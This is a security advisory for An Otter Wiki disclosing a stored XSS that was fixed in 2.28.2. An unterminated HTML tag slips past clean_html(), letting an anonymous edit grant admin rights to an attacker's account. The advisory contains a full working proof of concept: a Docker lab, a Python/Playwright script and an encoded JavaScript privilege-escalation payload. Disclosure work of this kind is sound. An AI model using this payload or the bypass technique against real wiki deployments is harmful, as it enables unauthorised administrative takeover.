https://github.com/redimp/otterwiki

## Finding 1: Stored XSS via an unterminated HTML tag passing clean_html() (anonymous edit to admin takeover)

## Disclosure

 - 23 Dec 2026 - reported via https://github.com/redimp/otterwiki/security/advisories/GHSA-rf8c-m3mh-6795
 - 23 Dec 2026 - fixed in commit [ee54cff](https://github.com/redimp/otterwiki/commit/ee54cff7a66d77c560f312072ce85f68522186d2), released in [v2.28.2](https://github.com/redimp/otterwiki/releases/tag/v2.28.2); advisory closed without publication
 - 28 Dec 2026 - disclosed
<img width="884" height="974" alt="image" src="https://github.com/user-attachments/assets/75d0bcbf-62d9-4672-999f-0a2de5d7ca73" />


### Version

<= 2.28.1 (fixed in 2.28.2)

## Summary

The HTML allowlist in An Otter Wiki (`clean_html()` in `otterwiki/renderer.py`) inspects each raw HTML block in isolation with BeautifulSoup and, when every element it finds is allowed, returns the original input string. A tag whose closing `>` is missing inside the block is not reported as an element by `html.parser`, so its attributes are never checked. When the page is assembled, the `>` of the following paragraph's `<p>` closes the dangling tag, and the final BeautifulSoup pass in `markdown()` serializes it as a complete element with an active event handler. With the default configuration (`WRITE_ACCESS=ANONYMOUS`), an unauthenticated visitor can store such a page, and the script runs in the browser of every user who opens it, including administrators. This was demonstrated end to end on 2.28.1: an anonymous edit caused an admin viewing the page to grant admin rights to an attacker-registered account.

## Details

`clean_html()` (otterwiki/renderer.py, v2.28.1) parses its input with `BeautifulSoup(html, 'html.parser')`, walks `soup.find_all(True)` against `ALLOWED_TAGS` / `ALLOWED_ATTRIBUTES`, and escapes the whole block only if a disallowed tag or attribute is found. Otherwise it returns `html`, the original string, not the parsed result. Both `inline_html()` and `block_html()` of `OtterwikiMdRenderer` call it.

For this markdown:

```
<div>
<img src=x onerror=alert(1) 

foo
```

mistune emits the HTML block `<div>\n<img src=x onerror=alert(1) \n`. `html.parser` treats the unterminated `<img ...` as trailing text and reports only `div`, which is allowed, so the block is returned verbatim. The renderer then appends `<p>foo</p>`, and the concatenated string becomes `<img src=x onerror=alert(1) \n<p>foo</p>`. The final `BeautifulSoup(html, 'html.parser')` pass at the end of `markdown()` parses this as an `img` element with attributes `<p`, `onerror` and `src` and serializes it as `<img <p="" onerror="alert(1)" src="x"/>`. Browsers execute the handler.

Rendering the two variants through the shipped renderer on main at commit 9f93066 gives the same result as 2.28.1 (`clean_html()` is identical between the two):

```
closed:   '&lt;div&gt;\n&lt;img src=x onerror=alert(1) &gt;\n<p>foo</p>\n'
unclosed: '<div>\n<img <p="" onerror="alert(1)" src="x"/>foo\n</div>'
```

Defaults that make this reachable without an account, from `otterwiki/server.py`: `READ_ACCESS="ANONYMOUS"`, `WRITE_ACCESS="ANONYMOUS"`. The page response carries no Content-Security-Policy header, so inline handlers are not blocked. If an operator sets `WRITE_ACCESS` to `REGISTERED` or `APPROVED`, the attacker needs an account with edit permission (with `AUTO_APPROVAL=True`, also the default, self-registration grants that).

## Proof of Concept

Tested on 2.28.1 with the default configuration.

1. Create a working directory and the compose file (An Otter Wiki 2.28.1 image with its default configuration, plus a Playwright container that provides Chromium).

```bash
mkdir -p otterwiki-xss/work && cd otterwiki-xss
cat > docker-compose.yml <<'EOF'
services:
  wiki:
    image: redimp/otterwiki:2.28.1
    ports:
      - "127.0.0.1:22080:80"
    mem_limit: 768m
    cpus: 1.0
  browser:
    image: mcr.microsoft.com/playwright/python:v1.49.0-noble
    command: ["sleep", "infinity"]
    mem_limit: 1g
    cpus: 1.0
    volumes:
      - ./work:/work
    working_dir: /work
EOF
```

2. Start both containers and install the Playwright Python package in the browser container (the image ships the browsers).

```bash
docker compose -p otterwiki-xss up -d
docker compose -p otterwiki-xss exec -T browser pip install -q --break-system-packages playwright==1.49.0
curl -s -o /dev/null -w '%{http_code}\n' http://127.0.0.1:22080/
```

Output of the curl command (pip notices trimmed):

```
200
```

3. Create the PoC script. It registers two accounts (the first registered account becomes admin, `mallory` is a normal user), saves a page without being logged in, then opens that page in headless Chromium as the admin and checks the `is_admin` flag of `mallory` on the admin user management page. The JavaScript payload loads `/-/admin/user_management`, ticks every unticked `is_admin` box in that form and posts it back.

```bash
cat > work/poc.py <<'EOF'
import base64, re, sys, urllib.parse, urllib.request, http.cookiejar
from playwright.sync_api import sync_playwright

B = sys.argv[1].rstrip('/')

def session():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def get(s, path):
    try:
        r = s.open(B + path)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def post(s, form_path, path, **data):
    _, page = get(s, form_path)
    m = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', page)
    data['csrf_token'] = m.group(1) if m else ''
    body = urllib.parse.urlencode(data).encode()
    try:
        r = s.open(B + path, body)
        return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def register(email):
    return post(session(), '/-/register', '/-/register', email=email,
                name=email.split('@')[0], password1='canary-pass-1', password2='canary-pass-1')[0]

def login(email):
    s = session()
    post(s, '/-/login', '/-/login', email=email, password='canary-pass-1')
    return s

def is_admin(email):
    # read the is_admin checkbox for this user from the admin's user management page
    _, h = get(login('admin@example.test'), '/-/admin/user_management')
    rows = h.split('<tr')
    for r in rows:
        if email in r:
            m = re.search(r'name="is_admin" value="\d+"\s*(checked)?', r)
            return bool(m and m.group(1))
    return None

mode = sys.argv[2] if len(sys.argv) > 2 else 'all'
if mode in ('all', 'setup'):
    print('register admin:', register('admin@example.test'))
    print('register mallory:', register('mallory@example.test'))
print('admin is admin:', is_admin('admin@example.test'), '| mallory is admin:', is_admin('mallory@example.test'))

JS = """fetch('/-/admin/user_management').then(r=>r.text()).then(t=>{
 let f=new DOMParser().parseFromString(t,'text/html').querySelector('input[name=is_admin]').closest('form');
 let d=new FormData(f);f.querySelectorAll('input[name=is_admin]').forEach(i=>{if(!i.checked)d.append('is_admin',i.value)});
 return fetch('/-/admin/user_management',{method:'POST',body:d})}).then(()=>{document.title='CANARY-XSS-RAN'})"""
ATTR = "src=x onerror=eval(atob('%s'))" % base64.b64encode(JS.encode()).decode()

pages = {
    'control-closed': "# control\n\n<div>\n<img %s >\n\nfoo\n" % ATTR,
    'control-benign': "# benign\n\n<div>\n<img src=x alt=hello\n\nfoo\n",
    'exploit': "# exploit\n\n<div>\n<img %s \n\nfoo\n" % ATTR,
}
only = sys.argv[3:] or list(pages)
with sync_playwright() as p:
    for name in only:
        md = pages[name]
        code, _ = post(session(), '/%s/edit' % name, '/%s/save' % name, content=md, commit='x')
        _, html = get(session(), '/' + name)
        served = [l.strip()[:70] for l in html.splitlines()
                  if ('<img' in l or '&lt;img' in l) and 'og:' not in l and '/static/img/' not in l]
        print('\n[%s] anonymous save -> %s' % (name, code))
        print('  served:', served)
        b = p.chromium.launch()
        g = b.new_page()
        g.goto(B + '/-/login')
        g.fill('input[name=email]', 'admin@example.test')
        g.fill('input[name=password]', 'canary-pass-1')
        g.locator('input[name=password]').press('Enter')
        g.wait_for_load_state('load')
        g.goto(B + '/' + name)
        g.wait_for_timeout(3000)
        print('  admin opens page in Chromium, title =', repr(g.title()))
        b.close()
        print('  mallory is admin now:', is_admin('mallory@example.test'))
EOF
```

4. Control cases. `control-closed` is the same `img` tag with an `onerror` handler, but closed with `>` inside its HTML block. `control-benign` is the unclosed-tag layout with no event handler.

```bash
docker compose -p otterwiki-xss exec -T browser python3 /work/poc.py http://wiki all control-closed control-benign
```

Output:

```
register admin: 200
register mallory: 200
admin is admin: True | mallory is admin: False

[control-closed] anonymous save -> 200
  served: ["&lt;img src=x onerror=eval(atob('ZmV0Y2goJy8tL2FkbWluL3VzZXJfbWFuYWdlb"]
  admin opens page in Chromium, title = 'control - An Otter Wiki'
  mallory is admin now: False

[control-benign] anonymous save -> 200
  served: ['<img <p="" alt="hello" src="x"/>foo']
  admin opens page in Chromium, title = 'benign - An Otter Wiki'
  mallory is admin now: False
```

The closed tag is detected by the allowlist and the whole block is HTML-escaped. Nothing runs and `mallory` stays a normal user.

5. Exploit case. The same `img` tag, but the `>` is missing before the blank line that ends the HTML block.

```bash
docker compose -p otterwiki-xss exec -T browser python3 /work/poc.py http://wiki check exploit
```

Output:

```
admin is admin: True | mallory is admin: False

[exploit] anonymous save -> 200
  served: ['<img <p="" onerror="eval(atob(\'ZmV0Y2goJy8tL2FkbWluL3VzZXJfbWFuYWdlbWV']
  admin opens page in Chromium, title = 'CANARY-XSS-RAN'
  mallory is admin now: True
```

The page was saved by an anonymous visitor, served with a live `onerror` attribute, the handler ran in the admin's Chromium session (page title changed to `CANARY-XSS-RAN`), and the anonymous attacker's account `mallory` now has the admin flag.

6. Optional, confirm the edit was anonymous:

```bash
curl -s http://127.0.0.1:22080/exploit/history | grep -o 'Anonymous' | head -1
```

Output:

```
Anonymous
```

7. Clean up:

```bash
docker compose -p otterwiki-xss down -v
```

## Impact

Any party who can edit a page (with the default configuration, any unauthenticated visitor) can store JavaScript that runs in the origin of the wiki for every user who views the page. No click is needed beyond opening the page. Demonstrated on 2.28.1: when an administrator opened the page, the script used the admin's session to submit the user management form and granted the admin flag to an account registered by the attacker. Admin rights in An Otter Wiki give control of all application settings, user accounts and permissions, and access to every page. In deployments that restrict read access (`READ_ACCESS=REGISTERED` or `APPROVED`), the same script can read pages the attacker cannot see. Not demonstrated: exfiltration of page content to an external host.

## Fix

Fixed in v2.28.2 by commit [ee54cff](https://github.com/redimp/otterwiki/commit/ee54cff7a66d77c560f312072ce85f68522186d2), "fix: escape html blocks that end in an unterminated tag". Upgrade to 2.28.2 or later.

## CWE

CWE-79: Improper Neutralization of Input During Web Page Generation (Cross-site Scripting)

## CVSS

CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:H/A:N (8.2 High)

PR:N because anonymous editing is the default. UI:R because a victim has to open the page. S:C because script runs in the victim's browser session. I:H because the demonstrated effect is a privilege escalation to wiki administrator. C:L because under the default configuration all pages are already readable anonymously; deployments with restricted read access would warrant C:H. With `WRITE_ACCESS` restricted to registered users the vector is PR:L (7.6 High).
